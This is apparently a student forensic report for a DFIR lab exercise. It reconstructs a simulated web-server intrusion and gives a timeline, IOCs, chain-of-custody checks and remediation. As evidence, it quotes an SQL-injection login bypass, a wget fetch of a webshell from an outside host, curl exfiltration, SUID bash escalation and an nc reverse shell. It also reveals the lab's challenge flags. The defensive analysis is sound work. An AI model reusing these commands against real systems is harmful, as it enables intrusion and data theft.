# Informe forense — Incidente PhantomCorp (`phantomcorp-web`)

**Grupo:** 04 · **Integrantes:** [INTEGRANTES.md](INTEGRANTES.md) · **Fecha:** 2026-12-21
**Sistema afectado:** `phantomcorp-web` (`10.0.0.5`) · **Tipo:** intrusión + exfiltración

## 0. Declaración de uso de IA

Se utilizó un asistente de IA (Gemini) para asistir en el análisis correlacionado de la evidencia del caso, la redacción estructurada de este informe y del mini-research, y la implementación de las dos funciones pendientes en [src/timeline.py](src/timeline.py).

- **Qué se originó/modificó con asistencia:** el texto de `informe.md`, `research.md` y las funciones `construir_timeline()` y `clasificar_fase()` en [src/timeline.py](src/timeline.py).
- **Cómo se verificó:** se contrastó cada dato, ruta, timestamp y número de línea directamente contra los archivos originales de `labs/lab11-forensia/caso/` (sin modificarlos); se verificaron los SHA-256 de los 9 archivos contra `evidencia.sha256` (detectando la alteración de `logs/auth.log`); y se validaron los SHA-256 de las 5 flags contra `labs/lab11-forensia/retos.manifest` (5/5 coincidentes). La revisión, comprensión y los commits finales corresponden al grupo.

## 1. Resumen del incidente

El 5 de septiembre de 2026 a las 02:14 UTC, la IP externa `185.220.101.42` inició reconocimiento y enumeración web sobre `phantomcorp-web` (`10.0.0.5`). Tras eludir la autenticación de `/portal-rrhh/login` mediante inyección SQL (`user=admin'--`), accedió a `/backup/rrhh.conf` y obtuvo ejecución remota de comandos (RCE) en `/api/reporte`. Desde allí descargó un webshell alojado en `45.13.37.7`, ingresó por SSH como `www-data`, escaló privilegios a `root` abusando del binario SUID `/usr/local/bin/system-check` y dejó persistencia mediante cron (`/etc/cron.d/phantom-maint`) y un usuario backdoor (`phantom-svc`, UID 0). Finalmente, empaquetó y exfiltró `/app/priv/clientes.db.txt` (48.210 bytes) hacia `http://45.13.37.7/upload`, mantuvo una reverse shell activa (`45.13.37.7:4444`) y se detectó alteración posterior en `logs/auth.log`.

## 2. Hallazgos y flags verificadas (R1–R5)

Todas las flags fueron verificadas por SHA-256 contra `labs/lab11-forensia/retos.manifest` (5/5 correctas):

| Reto | Hallazgo | Flag | Evidencia (`archivo:línea`) |
|---|---|---|---|
| **R1** | Vector de entrada (SQLi -> RCE) | `FLAG{dfir_vector_sqli}` | `logs/access.log:19` (URL-encodeado en `cmd=echo%20FLAG%7Bdfir_vector_sqli%7D%20%3E%20/tmp/.p`) |
| **R2** | Webshell en disco | `FLAG{dfir_webshell_hallado}` | `disco/var/www/uploads/shell.php.evidencia.txt:7` |
| **R3** | Escalada de privilegios (SUID) | `FLAG{dfir_privesc_suid}` | `memoria/bash_history.txt:7` |
| **R4** | Conexión C2 y exfiltración | `FLAG{dfir_c2_exfil}` | `memoria/bash_history.txt:9` (`http://45.13.37.7/upload?tag=FLAG{dfir_c2_exfil}`) |
| **R5** | Evidencia alterada (custodia) | `FLAG{dfir_custodia_alterada}` | `logs/auth.log:8` (hash mismatch en `evidencia.sha256:5`) |

> Nota sobre `./ctf status 11`: la verificación local se realizó por SHA-256 directamente en PowerShell contra `retos.manifest` porque en este entorno Windows no hay `bash`/`python3` operativo en PATH para invocar `./ctf`.

## 3. Cadena de custodia

Se verificó la integridad SHA-256 de los 9 archivos listados en `evidencia.sha256` (normalizando saltos de línea CRLF→LF propios del checkout en Windows, sin modificar los archivos del caso):

```text
disco/etc/passwd.snippet: OK
disco/listado.txt: OK
disco/var/www/uploads/shell.php.evidencia.txt: OK
logs/access.log: OK
logs/auth.log: FAILED
  esperado: 0000decafbad0000f1e2d3c4b5a6978800112233445566778899aabbccddeeff
  actual:   7d18039d128d0df7a245ca02f469ea02cd1d4f205a24fb33c5bcf7041b66e9ab
memoria/bash_history.txt: OK
memoria/lsof.txt: OK
memoria/netstat.txt: OK
memoria/pslist.txt: OK
```

**Implicancia del hallazgo:** `logs/auth.log` falló la verificación de hash registrada en `evidencia.sha256:5`. Al inspeccionar el archivo se observa la marca de líneas eliminadas (`logs/auth.log:5`) y la nota del forense con el marcador recuperado del journal (`FLAG{dfir_custodia_alterada}`, `logs/auth.log:6-8`). Esto demuestra manipulación posterior a la captura: `auth.log` no puede presentarse como evidencia intacta por sí solo y toda conclusión basada en ese archivo debe documentar la ruptura de integridad y corroborarse con fuentes independientes íntegras (`access.log`, artefactos de disco y memoria).

## 4. Línea de tiempo del ataque

Fecha de todos los eventos: **2026-09-05 (UTC)**.

| Hora (UTC) | Fase / Evento | Evidencia (`archivo:línea`) |
|---|---|---|
| `02:14:03` | Reconocimiento inicial: `GET /` con User-Agent `zgrab/0.x` desde `185.220.101.42` (HTTP 200) | `logs/access.log:6` |
| `02:14:19–02:14:22` | Enumeración con `gobuster/3.6`: `/robots.txt` (200), `/admin` (404), `/login` (404), `/backup` (301), `/portal-rrhh` (200), `/uploads` (301) | `logs/access.log:7-12` |
| `02:16:40–02:16:58` | Dos intentos fallidos de login (`POST /portal-rrhh/login`, HTTP 401) con `curl/8.5` | `logs/access.log:14-15` |
| `02:17:22` | Explotación SQLi en `POST /portal-rrhh/login` (`user=admin'--`, HTTP 200) | `logs/access.log:16` |
| `02:17:41` | Lectura de configuración expuesta: `GET /backup/rrhh.conf` (HTTP 200) | `logs/access.log:17` |
| `02:18:10–02:18:33` | RCE en `/api/reporte?token=phantom-api-7c1e`: ejecuta `id` y luego `echo FLAG{dfir_vector_sqli} > /tmp/.p` (archivo de 12 bytes creado a las 02:18) | `logs/access.log:18-19`, `disco/listado.txt:3` |
| `02:19:02–02:19:48` | Descarga de webshell desde `http://45.13.37.7/s.php` hacia `/var/www/uploads/shell.php` (431 bytes), prueba `?c=whoami` (HTTP 200); proceso `wget` (PID 1201) y conexión `TIME_WAIT` a `45.13.37.7:80` | `logs/access.log:20-21`, `disco/listado.txt:4`, `disco/var/www/uploads/shell.php.evidencia.txt:5-9`, `memoria/pslist.txt:6`, `memoria/netstat.txt:5`, `memoria/bash_history.txt:4` |
| `02:19:55` | Acceso SSH aceptado para `www-data` desde `185.220.101.42` (`sshd[1201]`); sesión `bash` interactiva (PID 1240) | `logs/auth.log:2`, `memoria/pslist.txt:7` |
| `02:20:31` | Intento fallido de escalada vía `sudo /bin/bash` como `www-data` | `logs/auth.log:3` |
| `02:21:04` | Escalada a `root` (`uid=33 euid=0`) mediante copia SUID de bash en `/usr/local/bin/system-check` (1.113.504 bytes); `find / -perm -4000`, ejecución con `-p -c 'id'` y marcador `FLAG{dfir_privesc_suid}` | `logs/auth.log:4`, `disco/listado.txt:5`, `memoria/pslist.txt:8`, `memoria/lsof.txt:4`, `memoria/bash_history.txt:5-7` |
| `02:22` | Instalación de persistencia `/etc/cron.d/phantom-maint` (62 bytes, relanza el webshell cada 5 min); creación del usuario backdoor `phantom-svc` (UID 0, shell `/bin/bash`) | `disco/listado.txt:6`, `disco/var/www/uploads/shell.php.evidencia.txt:9`, `disco/etc/passwd.snippet:4` |
| `02:23:15` | Acceso a `/app/priv/clientes.db.txt` vía webshell (`48210` bytes), empaquetado en `/tmp/.exfil/clientes.tar.gz`, exfiltración con `curl` a `http://45.13.37.7/upload?tag=FLAG{dfir_c2_exfil}` y borrado de historial (`history -c`) | `logs/access.log:22`, `disco/listado.txt:7`, `memoria/lsof.txt:5`, `memoria/bash_history.txt:8-10` |
| `02:30` | Captura de RAM: reverse shell/C2 activa `nc 45.13.37.7 4444` (PID 1490, `root`, `10.0.0.5:41022 -> 45.13.37.7:4444`, estado `ESTABLISHED`) | `memoria/pslist.txt:1,9`, `memoria/netstat.txt:4`, `memoria/lsof.txt:3` |
| `02:45:00` | Cierre de conexión SSH de `185.220.101.42` (`sshd[1440]`) | `logs/auth.log:9` |
| Post-captura | Alteración de `logs/auth.log` (eliminación de líneas) detectada por fallo de hash SHA-256 en la cadena de custodia | `evidencia.sha256:5`, `logs/auth.log:5-8` |

Para automatizar el parseo y etiquetado por fase sobre `access.log` se incluye [src/timeline.py](src/timeline.py).

## 5. Indicadores de compromiso (IOCs)

Todos los indicadores provienen estrictamente de la evidencia del caso:

| Tipo | Valor | Dónde apareció |
|---|---|---|
| IP atacante | `185.220.101.42` | `logs/access.log:6-12,14-22`, `logs/auth.log:2,9` |
| IP/puerto C2 (reverse shell) | `45.13.37.7:4444` | `memoria/pslist.txt:9`, `memoria/netstat.txt:4`, `memoria/lsof.txt:3` |
| IP/puerto C2 (HTTP drop/exfil) | `45.13.37.7:80` (`http://45.13.37.7/s.php`, `http://45.13.37.7/upload`) | `logs/access.log:20`, `memoria/netstat.txt:5`, `memoria/bash_history.txt:4,9`, `disco/var/www/uploads/shell.php.evidencia.txt:6` |
| Archivo malicioso (webshell) | `/var/www/uploads/shell.php` (431 bytes) | `logs/access.log:20-22`, `disco/listado.txt:4`, `disco/var/www/uploads/shell.php.evidencia.txt:1` |
| Hash SHA-256 evidencia webshell | `38f7251c9fe2f554a2a9808fea0b154f1f4e88f7b47c1e4afbd589055a22fc42` (`shell.php.evidencia.txt`) | `evidencia.sha256:3` |
| Binario SUID backdoor | `/usr/local/bin/system-check` (1.113.504 bytes, copia de `bash`) | `disco/listado.txt:5`, `logs/auth.log:4`, `memoria/pslist.txt:8`, `memoria/lsof.txt:4`, `memoria/bash_history.txt:6` |
| Artefactos temporales / exfil | `/tmp/.p` (12 bytes), `/tmp/.exfil/clientes.tar.gz` (48.210 bytes) | `logs/access.log:19`, `disco/listado.txt:3,7`, `memoria/lsof.txt:5`, `memoria/bash_history.txt:8-9` |
| Usuario backdoor | `phantom-svc` (`x:0:0:service::/root:/bin/bash`) | `disco/etc/passwd.snippet:4` |
| Persistencia | `/etc/cron.d/phantom-maint` (62 bytes, relanza webshell cada 5 min) | `disco/listado.txt:6`, `disco/var/www/uploads/shell.php.evidencia.txt:9` |
| Token de API expuesto/abusado | `phantom-api-7c1e` | `logs/access.log:18-20` |
| Procesos sospechosos (PID) | `1201` (`sh/wget`), `1240` (`bash`), `1477` (`system-check`), `1490` (`nc`) | `memoria/pslist.txt:6-9`, `memoria/netstat.txt:4-5`, `memoria/lsof.txt:3-5` |
| User-Agents de escaneo/ataque | `Mozilla/5.0 zgrab/0.x`, `gobuster/3.6`, `curl/8.5` | `logs/access.log:6-12,14-22` |

## 6. Alcance del daño

- **Datos comprometidos / exfiltrados:** se leyó y exfiltró `/app/priv/clientes.db.txt` (48.210 bytes) empaquetado como `/tmp/.exfil/clientes.tar.gz` hacia `http://45.13.37.7/upload` (`logs/access.log:22`, `memoria/bash_history.txt:8-9`). Además, el atacante accedió a `/backup/rrhh.conf` (`logs/access.log:17`) y leyó `/var/www/.env` (`memoria/bash_history.txt:3`), por lo que todas las credenciales y secretos contenidos en esos archivos deben considerarse comprometidos.
- **Persistencia establecida:**
  1. Tarea programada `/etc/cron.d/phantom-maint` que relanza el webshell cada 5 minutos (`disco/listado.txt:6`, `disco/var/www/uploads/shell.php.evidencia.txt:9`).
  2. Cuenta con privilegios de `root` `phantom-svc` (UID 0) en `/etc/passwd` (`disco/etc/passwd.snippet:4`).
  3. Copia SUID de `bash` en `/usr/local/bin/system-check` (`disco/listado.txt:5`).
  4. Webshell `/var/www/uploads/shell.php` (`disco/listado.txt:4`).
- **¿Sigue adentro?** En la captura de RAM de las `02:30` UTC existía una reverse shell `ESTABLISHED` hacia `45.13.37.7:4444` (PID `1490`, `root`). Aunque la sesión SSH de `185.220.101.42` se cerró a las `02:45:00` UTC (`logs/auth.log:9`), el atacante conserva vías de reingreso activas (cron, webshell, usuario `phantom-svc` y binario SUID) hasta que se ejecute la contención y erradicación completa.

## 7. Contención y erradicación (recomendaciones)

1. **Contención inmediata:**
   - Aislar `phantomcorp-web` (`10.0.0.5`) de la red preservando primero la captura de memoria y disco.
   - Bloquear en firewall/IDS el tráfico entrante y saliente con `185.220.101.42` y `45.13.37.7` (puertos `80` y `4444`).
   - Terminar los procesos maliciosos activos (PIDs `1490`, `1477`, `1240`, `1201`).
2. **Erradicación:**
   - Eliminar `/etc/cron.d/phantom-maint`, `/var/www/uploads/shell.php`, `/usr/local/bin/system-check`, `/tmp/.p` y `/tmp/.exfil/clientes.tar.gz`.
   - Eliminar o bloquear el usuario backdoor `phantom-svc` y revisar `/etc/passwd`, `/etc/shadow`, `~/.ssh/authorized_keys` y otros crons/servicios.
   - Evaluar reconstrucción limpia del servidor desde una imagen confiable, dado que se obtuvo `root`.
3. **Rotación y remediación:**
   - Rotar el token `phantom-api-7c1e`, las credenciales de `www-data`/`root` y todos los secretos expuestos en `/var/www/.env` y `/backup/rrhh.conf`.
   - Corregir la SQLi en `/portal-rrhh/login` usando consultas parametrizadas.
   - Retirar `/backup/` del document root o restringir su acceso.
   - Eliminar la inyección de comandos en `/api/reporte` (no pasar entrada de usuario a una shell).
   - Impedir la ejecución de scripts (PHP) en `/uploads/` y auditar permisos SUID periódicamente (`find / -perm -4000`).
4. **Respuesta legal / cumplimiento:** evaluar notificación de brecha de datos personales por la exfiltración de `clientes.db.txt` y preservar el journal y los hashes de evidencia bajo cadena de custodia estricta.

## 8. Preguntas de análisis (P1–P5)

- **P1. ¿Por qué la RAM se captura antes que el disco? Ejemplo de este caso.**
  Porque la memoria RAM es más volátil: se pierde por completo al apagar o reiniciar el equipo, mientras que el disco persiste (orden de volatilidad, RFC 3227). En este caso, el atacante borró su historial en disco con `history -c` (`memoria/bash_history.txt:10`), pero la memoria conservó los comandos ejecutados (`bash_history.txt`), el árbol de procesos con la escalada y el C2 (`pslist.txt:6-9`), los descriptores abiertos (`lsof.txt`) y la conexión TCP `ESTABLISHED` a `45.13.37.7:4444` (`netstat.txt:4`).

- **P2. R5: ¿cómo supiste que el archivo fue alterado? ¿Por qué invalida la evidencia si no se documenta?**
  Al calcular el SHA-256 de `logs/auth.log` y compararlo con `evidencia.sha256:5`, el hash no coincidió (esperado `0000decafbad...ddeeff`, actual `7d18039d...6e9ab`), a diferencia de los otros 8 archivos que dieron `OK`. Además, el propio archivo muestra marcas de líneas eliminadas (`logs/auth.log:5-8`). Si esa alteración no se documenta en la cadena de custodia, se pierde la garantía de integridad y autenticidad de la evidencia: una parte puede impugnar todo el paquete probatorio porque no se puede demostrar qué fue agregado, borrado o modificado ni quién lo hizo.

- **P3. Correlacioná tres artefactos (log + disco + memoria) que apunten al mismo evento con el mismo timestamp.**
  La descarga y puesta en marcha del webshell el `2026-09-05` a las `02:19` UTC:
  1. **Log** (`logs/access.log:20`): a las `02:19:02` se registra el `GET /api/reporte?...&cmd=wget%20http://45.13.37.7/s.php%20-O%20/var/www/uploads/shell.php`.
  2. **Disco** (`disco/listado.txt:4`): a las `02:19` aparece creado `/var/www/uploads/shell.php` (431 bytes).
  3. **Memoria** (`memoria/pslist.txt:6` y `memoria/netstat.txt:5`): figura el proceso PID `1201` (`sh -c wget http://45.13.37.7/s.php`) con el socket en `TIME_WAIT` hacia `45.13.37.7:80`.

- **P4. El atacante corrió `history -c`. ¿Por qué igual pudiste recuperar sus comandos?**
  Porque `history -c` limpia la lista en memoria de la sesión actual/evita volcarla al archivo `.bash_history` del disco al cerrar, pero los comandos ejecutados previamente permanecen en buffers/estructuras de la RAM del proceso `bash` mientras no se sobrescriban o apague el sistema. Con técnicas de forensia de memoria (en producción, Volatility 3 `linux.bash`) se recuperan directamente desde el volcado de RAM.

- **P5. ¿Por qué un buen forense tiene que entender cómo ataca un pentester?**
  Porque para reconstruir un incidente hay que reconocer los patrones de una intrusión real: cómo encadena un atacante recon → enumeración → explotación (SQLi, RCE) → persistencia → escalada (SUID) → exfiltración → anti-forensia (`history -c`, edición de logs). Conocer el *playbook* ofensivo permite formular hipótesis precisas, priorizar qué artefactos buscar (por ejemplo, revisar SUID, cron, `uploads/` y conexiones salientes) y proponer remediaciones que cierren la causa raíz y no solo el síntoma.
